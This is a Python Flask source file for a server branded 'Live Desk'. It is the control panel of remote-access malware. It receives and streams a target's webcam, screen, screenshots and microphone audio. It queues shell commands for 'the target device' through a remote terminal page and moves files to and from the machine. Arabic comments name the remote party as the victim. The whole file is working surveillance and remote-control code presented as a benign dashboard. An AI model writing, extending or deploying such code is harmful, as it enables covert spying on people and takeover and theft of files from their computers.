from collections import deque
from struct import pack
from threading import Condition, Lock

from flask import Flask, Response, request

app = Flask(__name__)

# ====== حالة الوسائط ======
frame_ready = Condition()
latest_frames = {"camera": None, "screen": None}
frame_numbers = {"camera": 0, "screen": 0}
latest_screenshot = None
audio_ready = Condition()
audio_chunks = deque(maxlen=10)
audio_frame_number = 0
AUDIO_SAMPLE_RATE = 16000

# ====== حالة الطرفية ونقل الملفات ======
terminal_lock = Lock()
command_queue = deque()
result_queue = deque()

# مخازن مؤقتة للملفات
# المفتاح سيكون اسم الملف، والقيمة ستكون bytearray
download_storage = {}
upload_storage = {}

NAV_ITEMS = (
    ("Camera", "/", "camera"),
    ("Screen share", "/screen", "screen"),
    ("Screenshot", "/shot", "shot"),
    ("Terminal", "/terminal", "terminal"),
)

PAGE_STYLE = """
<style>
:root {
    font-family: "Segoe UI", Arial, sans-serif;
    color: #253244;
    background: #7b8796;
}
* { box-sizing: border-box; }
body { min-height: 100vh; margin: 0; background: #7b8796; }
a { color: inherit; }
.page { width: min(980px, calc(100% - 32px)); margin: 0 auto; padding: 24px 0 48px; }
.topbar { display: flex; align-items: center; justify-content: space-between; gap: 20px; margin-bottom: 36px; }
.brand { display: flex; align-items: center; gap: 10px; text-decoration: none; font-size: 18px; font-weight: 700; color: #fff; }
.brand-mark { display: grid; width: 34px; height: 34px; place-items: center; border-radius: 9px; background: #dce3eb; color: #30455d; font-size: 18px; }
.nav { display: flex; flex-wrap: wrap; gap: 8px; }
.nav-link, .button { display: inline-flex; align-items: center; justify-content: center; min-height: 38px; padding: 0 14px; border: 1px solid #c1cad4; border-radius: 8px; background: #e6eaf0; color: #334459; text-decoration: none; font-weight: 600; font: inherit; cursor: pointer; }
.nav-link:hover, .button:hover { background: #f3f5f8; }
.nav-link.active, .button.primary { border-color: #405d7b; background: #405d7b; color: #fff; }
.intro { margin-bottom: 20px; }
.eyebrow { margin: 0 0 8px; color: #eaf0f6; font-size: 12px; font-weight: 700; letter-spacing: .1em; text-transform: uppercase; }
h1 { margin: 0; color: #fff; font-size: clamp(28px, 4vw, 40px); }
.subtitle { margin: 8px 0 0; color: #edf0f4; line-height: 1.5; }
.card { overflow: hidden; padding: 20px; border: 1px solid #c1cad4; border-radius: 14px; background: #e6eaf0; box-shadow: 0 10px 24px rgba(28, 39, 54, .16); }
.card-heading { display: flex; align-items: center; justify-content: space-between; gap: 16px; margin-bottom: 14px; }
h2 { margin: 0; font-size: 18px; }
.badge { display: inline-flex; align-items: center; gap: 8px; color: #526174; font-size: 13px; }
.dot { width: 8px; height: 8px; border-radius: 50%; background: #3a9a70; }
.media-frame { overflow: hidden; min-height: 160px; border: 1px solid #b5c0cd; border-radius: 10px; background: #263445; }
.media-frame img { display: block; width: 100%; max-height: 72vh; object-fit: contain; }
.media-frame:fullscreen { display: grid; width: 100vw; height: 100vh; max-height: 100vh; place-items: center; border: 0; border-radius: 0; background: #17212d; }
.media-frame:fullscreen img { width: 100%; height: 100%; max-height: 100vh; object-fit: contain; }
.actions { display: flex; flex-wrap: wrap; gap: 9px; margin-top: 14px; }
.audio-controls { display: flex; flex-wrap: wrap; align-items: center; gap: 9px; margin-top: 14px; padding-top: 14px; border-top: 1px solid #c1cad4; }
.audio-status { color: #526174; font-size: 13px; }
.empty { display: grid; min-height: 180px; place-items: center; padding: 24px; border: 1px dashed #aab6c4; border-radius: 10px; color: #596a7e; text-align: center; line-height: 1.6; }
.terminal-input { width: 100%; padding: 10px; border: 1px solid #b5c0cd; border-radius: 8px; font-family: monospace; font-size: 14px; background: #fff; }
.terminal-output { margin-top: 14px; padding: 14px; border-radius: 8px; background: #1e1e1e; color: #d4d4d4; font-family: monospace; font-size: 13px; white-space: pre-wrap; word-break: break-all; min-height: 200px; max-height: 500px; overflow-y: auto; }
@media (max-width: 640px) { .page { width: calc(100% - 22px); padding-top: 16px; } .topbar { align-items: flex-start; flex-direction: column; margin-bottom: 28px; } .card { padding: 15px; } .card-heading { align-items: flex-start; flex-direction: column; } }
</style>
"""

AUDIO_CONTROLS = """
<div class="audio-controls">
    <button id="audio-start-button" class="button primary" type="button" onclick="startAudio()">Enable audio</button>
    <button id="audio-mute-button" class="button" type="button" onclick="toggleAudioMute()" disabled>Mute</button>
    <span id="audio-status" class="audio-status" role="status">Audio is off</span>
</div>
"""

PAGE_SCRIPT = """
<script>
function toggleFullscreen() {
    const frame = document.getElementById("media-frame");
    const button = document.getElementById("fullscreen-button");
    if (!frame || !button) return;
    if (document.fullscreenElement) { document.exitFullscreen(); } 
    else if (frame.requestFullscreen) { frame.requestFullscreen().catch(() => { button.textContent = "Fullscreen unavailable"; }); } 
    else { button.textContent = "Fullscreen unavailable"; }
}
let audioContext = null, audioGain = null, audioReader = null, audioMuted = false, audioSampleRate = 16000;
async function startAudio() {
    const startButton = document.getElementById("audio-start-button"), muteButton = document.getElementById("audio-mute-button"), status = document.getElementById("audio-status");
    if (!startButton || !muteButton || !status || audioReader) return;
    startButton.disabled = true; status.textContent = "Connecting to microphone audio...";
    try {
        const AudioContextClass = window.AudioContext || window.webkitAudioContext;
        if (!AudioContextClass) throw new Error("Audio playback is not supported");
        audioContext = new AudioContextClass(); await audioContext.resume();
        audioGain = audioContext.createGain(); audioGain.connect(audioContext.destination);
        const response = await fetch("/audio_stream");
        if (!response.ok || !response.body) throw new Error("Could not connect to the audio stream");
        audioSampleRate = Number(response.headers.get("X-Audio-Sample-Rate")) || 16000;
        audioReader = response.body.getReader(); audioMuted = false; audioGain.gain.value = 1;
        muteButton.disabled = false; muteButton.textContent = "Mute"; status.textContent = "Microphone audio is playing";
        readAudioFrames().catch((error) => { status.textContent = "Audio stream stopped: " + error.message; startButton.disabled = false; startButton.textContent = "Reconnect audio"; audioReader = null; });
    } catch (error) { status.textContent = error.message; startButton.disabled = false; startButton.textContent = "Reconnect audio"; }
}
function toggleAudioMute() {
    if (!audioGain || !audioContext) return;
    audioMuted = !audioMuted;
    audioGain.gain.setTargetAtTime(audioMuted ? 0 : 1, audioContext.currentTime, 0.02);
    document.getElementById("audio-mute-button").textContent = audioMuted ? "Unmute" : "Mute";
    document.getElementById("audio-status").textContent = audioMuted ? "Microphone audio is muted in this page" : "Microphone audio is playing";
}
async function readAudioFrames() {
    let pending = new Uint8Array(0); let nextStart = audioContext.currentTime + 0.05;
    while (true) {
        const result = await audioReader.read(); if (result.done) throw new Error("Connection closed");
        const combined = new Uint8Array(pending.length + result.value.length);
        combined.set(pending); combined.set(result.value, pending.length); let offset = 0;
        while (combined.length - offset >= 4) {
            const size = new DataView(combined.buffer, combined.byteOffset + offset, 4).getUint32(0, false);
            if (combined.length - offset < 4 + size) break;
            if (size % 4 !== 0) throw new Error("Invalid audio packet");
            const bytes = combined.slice(offset + 4, offset + 4 + size);
            const samples = new Float32Array(bytes.buffer, bytes.byteOffset, size / 4);
            const buffer = audioContext.createBuffer(1, samples.length, audioSampleRate); buffer.copyToChannel(samples, 0);
            const source = audioContext.createBufferSource(); source.buffer = buffer; source.connect(audioGain);
            const startAt = Math.max(audioContext.currentTime + 0.02, nextStart); source.start(startAt);
            nextStart = startAt + buffer.duration; offset += 4 + size;
        }
        pending = combined.slice(offset);
    }
}
async function sendCommand() {
    const input = document.getElementById("terminal-input"), output = document.getElementById("terminal-output"), button = document.getElementById("terminal-button");
    if (!input || !output || !button) return;
    const cmd = input.value.trim(); if (!cmd) return;
    input.value = ""; button.disabled = true; output.textContent += "\\n> " + cmd;
    try {
        const sendResp = await fetch("/terminal", { method: "POST", headers: {"Content-Type": "application/json"}, body: JSON.stringify({command: cmd}) });
        if (!sendResp.ok) throw new Error("Failed to send command");
        output.textContent += "\\n[*] Waiting for result...";
        let attempts = 0;
        const interval = setInterval(async () => {
            attempts++; if (attempts > 30) { clearInterval(interval); button.disabled = false; output.textContent += "\\n[!] Timeout"; output.scrollTop = output.scrollHeight; return; }
            try {
                const resResp = await fetch("/terminal/results"); const data = await resResp.json();
                if (data.results && data.results.length > 0) { clearInterval(interval); button.disabled = false; data.results.forEach(r => output.textContent += "\\n" + r); output.scrollTop = output.scrollHeight; }
            } catch (e) {}
        }, 1000);
    } catch (e) { button.disabled = false; output.textContent += "\\n[-] Error: " + e.message; output.scrollTop = output.scrollHeight; }
}
document.addEventListener("fullscreenchange", () => { const button = document.getElementById("fullscreen-button"); if (button) { button.textContent = document.fullscreenElement ? "Exit fullscreen" : "Fullscreen"; } });
</script>
"""

def render_page(title, active_page, content):
    links = []
    for label, path, key in NAV_ITEMS:
        active = " active" if key == active_page else ""
        current = ' aria-current="page"' if key == active_page else ""
        links.append(f'<a class="nav-link{active}" href="{path}"{current}>{label}</a>')
    return f"""<!doctype html>
<html lang="en">
<head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <meta name="theme-color" content="#080d18">
    <title>{title} | Live Desk</title>
    {PAGE_STYLE}
</head>
<body>
    <main class="page">
        <header class="topbar">
            <a class="brand" href="/">
                <span class="brand-mark" aria-hidden="true">&#9678;</span>
                <span>Live Desk</span>
            </a>
            <nav class="nav" aria-label="Main navigation">
                {"".join(links)}
            </nav>
        </header>
        {content}
    </main>
    {PAGE_SCRIPT}
</body>
</html>"""

@app.route("/")
def home():
    content = f"""
    <section class="intro">
        <p class="eyebrow">Live Desk</p>
        <h1>Camera feed</h1>
        <p class="subtitle">Your live camera stream, ready when frames arrive.</p>
    </section>
    <section class="card">
        <div class="card-heading">
            <h2>Live camera</h2>
            <span class="badge"><span class="dot"></span>Live feed</span>
        </div>
        <div class="media-frame" id="media-frame">
            <img src="/video" alt="Live camera stream">
        </div>
        <div class="actions">
            <button id="fullscreen-button" class="button primary" type="button" onclick="toggleFullscreen()">Fullscreen</button>
        </div>
        {AUDIO_CONTROLS}
    </section>
    """
    return render_page("Camera", "camera", content)

@app.route("/screen")
def screen():
    content = f"""
    <section class="intro">
        <p class="eyebrow">Desktop</p>
        <h1>Screen share</h1>
        <p class="subtitle">View the latest frames from your shared screen.</p>
    </section>
    <section class="card">
        <div class="card-heading">
            <h2>Live screen</h2>
            <span class="badge"><span class="dot"></span>Live feed</span>
        </div>
        <div class="media-frame" id="media-frame">
            <img src="/screen_share" alt="Live screen share">
        </div>
        <div class="actions">
            <a class="button primary" href="/shot">Open latest screenshot</a>
            <a class="button" href="/">Camera</a>
            <button id="fullscreen-button" class="button" type="button" onclick="toggleFullscreen()">Fullscreen</button>
        </div>
        {AUDIO_CONTROLS}
    </section>
    """
    return render_page("Screen share", "screen", content)

@app.route("/shot", methods=["GET", "POST"])
def shot():
    global latest_screenshot
    if request.method == "POST":
        if request.mimetype != "image/jpeg": return "Expected an image/jpeg screenshot", 415
        image = request.get_data()
        if not image: return "Empty screenshot", 400
        with frame_ready: latest_screenshot = image
        return "Screenshot saved", 201
    with frame_ready: image_available = latest_screenshot is not None
    screenshot_section = ('<div class="media-frame" id="media-frame"><img src="/shot/image" alt="Latest screenshot"></div>' if image_available else '<div class="empty">No screenshot yet.</div>')
    fullscreen_button = ('<button id="fullscreen-button" class="button" type="button" onclick="toggleFullscreen()">Fullscreen</button>' if image_available else "")
    content = f"""
    <section class="intro">
        <p class="eyebrow">Snapshot</p>
        <h1>Latest screenshot</h1>
    </section>
    <section class="card">
        <div class="card-heading"><h2>Screenshot</h2><span class="badge">Latest capture</span></div>
        {screenshot_section}
        <div class="actions"><a class="button primary" href="/shot">Refresh</a><a class="button" href="/screen">Back</a>{fullscreen_button}</div>
    </section>
    """
    return render_page("Screenshot", "shot", content)

@app.route("/shot/image")
def shot_image():
    with frame_ready: image = latest_screenshot
    if image is None: return "No screenshot has been uploaded yet", 404
    return Response(image, mimetype="image/jpeg", headers={"Cache-Control": "no-store"})

def store_frame(source):
    if request.mimetype != "image/jpeg": return "Expected an image/jpeg frame", 415
    image = request.get_data()
    if not image: return "Empty frame", 400
    with frame_ready:
        latest_frames[source] = image
        frame_numbers[source] += 1
        received_number = frame_numbers[source]
        frame_ready.notify_all()
    return f"Received frame {received_number}", 200

@app.route("/receive_frame", methods=["POST"])
def receive_frame(): return store_frame("camera")

@app.route("/receive_screen_frame", methods=["POST"])
def receive_screen_frame(): return store_frame("screen")

@app.route("/receive_audio", methods=["POST"])
def receive_audio():
    global audio_frame_number
    if request.mimetype != "application/octet-stream": return "Expected float32 PCM audio", 415
    audio = request.get_data()
    if not audio or len(audio) % 4 != 0: return "Invalid audio chunk", 400
    if len(audio) > 65536: return "Audio chunk is too large", 413
    with audio_ready:
        audio_frame_number += 1
        audio_chunks.append((audio_frame_number, audio))
        audio_ready.notify_all()
    return "", 204

def stream_audio_frames():
    with audio_ready: last_sent = audio_frame_number
    while True:
        with audio_ready:
            audio_ready.wait_for(lambda: audio_frame_number > last_sent)
            chunks = [(number, audio) for number, audio in audio_chunks if number > last_sent]
        for number, audio in chunks:
            last_sent = number
            yield pack("!I", len(audio)) + audio

@app.route("/audio_stream")
def audio_stream():
    return Response(stream_audio_frames(), mimetype="application/octet-stream", headers={"Cache-Control": "no-store", "X-Accel-Buffering": "no", "X-Audio-Sample-Rate": str(AUDIO_SAMPLE_RATE), "X-Audio-Format": "float32le;channels=1"})

def stream_frames(source):
    last_sent = 0
    while True:
        with frame_ready:
            frame_ready.wait_for(lambda: frame_numbers[source] != last_sent)
            image = latest_frames[source]
            last_sent = frame_numbers[source]
        if image is not None: yield b"--frame\r\nContent-Type: image/jpeg\r\n\r\n" + image + b"\r\n"

@app.route("/video")
def video(): return Response(stream_frames("camera"), mimetype="multipart/x-mixed-replace; boundary=frame")

@app.route("/screen_share")
def screen_share(): return Response(stream_frames("screen"), mimetype="multipart/x-mixed-replace; boundary=frame")

# ====== مسارات الطرفية ======
@app.route("/terminal", methods=["GET", "POST"])
def terminal():
    if request.method == "POST":
        data = request.get_json()
        if not data or "command" not in data: return {"error": "missing command"}, 400
        with terminal_lock: command_queue.append(data["command"])
        return {"status": "queued"}, 200

    content = """
    <section class="intro">
        <p class="eyebrow">Terminal</p>
        <h1>Remote Terminal</h1>
        <p class="subtitle">Send commands to the target device.</p>
    </section>
    <section class="card">
        <div class="card-heading"><h2>Command</h2></div>
        <input type="text" id="terminal-input" class="terminal-input" placeholder="Enter command..." onkeydown="if(event.key==='Enter') sendCommand()">
        <div class="actions"><button id="terminal-button" class="button primary" type="button" onclick="sendCommand()">Execute</button></div>
        <div id="terminal-output" class="terminal-output">Ready.</div>
    </section>
    """
    return render_page("Terminal", "terminal", content)

@app.route("/terminal/poll", methods=["GET"])
def terminal_poll():
    with terminal_lock:
        if command_queue:
            cmd = command_queue.popleft()
            return {"command": cmd}, 200
    return {"command": None}, 200

@app.route("/terminal/result", methods=["POST"])
def terminal_result():
    data = request.get_json()
    if not data or "output" not in data: return {"error": "missing output"}, 400
    with terminal_lock: result_queue.append(data["output"])
    return {"status": "ok"}, 200

@app.route("/terminal/results", methods=["GET"])
def terminal_results():
    with terminal_lock:
        results = list(result_queue)
        result_queue.clear()
    return {"results": results}, 200

# ====== مسارات نقل الملفات ======

# 1. للتحميل (من الضحية للسيرفر)
@app.route("/file/upload_dl", methods=["POST"])
def file_upload_dl():
    # الضحية ترسل قطعة من الملف
    filename = request.args.get("filename")
    chunk = request.get_data()
    if not filename or not chunk: return {"error": "bad request"}, 400
    with terminal_lock:
        if filename not in download_storage: download_storage[filename] = bytearray()
        download_storage[filename].extend(chunk)
    return {"status": "ok"}, 200

@app.route("/file/get_dl", methods=["GET"])
def file_get_dl():
    # المتحكم يسحب الملف
    filename = request.args.get("filename")
    if filename not in download_storage: return {"error": "not found"}, 404
    with terminal_lock:
        data = bytes(download_storage[filename])
        del download_storage[filename] # حذف بعد السحب
    return data, 200, {'Content-Type': 'application/octet-stream'}

# 2. للرفع (من المتحكم للسيرفر، ثم للضحية)
@app.route("/file/upload_up", methods=["POST"])
def file_upload_up():
    # المتحكم يرفع قطعة
    filename = request.args.get("filename")
    chunk = request.get_data()
    if not filename or not chunk: return {"error": "bad request"}, 400
    with terminal_lock:
        if filename not in upload_storage: upload_storage[filename] = bytearray()
        upload_storage[filename].extend(chunk)
    return {"status": "ok"}, 200

@app.route("/file/get_up", methods=["GET"])
def file_get_up():
    # الضحية تسحب قطعة
    filename = request.args.get("filename")
    if filename not in upload_storage: return b"", 200 # ترجع فارغ لو الملف خلص
    with terminal_lock:
        # نسحب حجم أقصى 1 ميجا في المرة
        data = bytes(upload_storage[filename][:1048576])
        del upload_storage[filename][:1048576]
        if len(upload_storage[filename]) == 0: del upload_storage[filename]
    return data, 200, {'Content-Type': 'application/octet-stream'}

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000, threaded=True, use_reloader=False)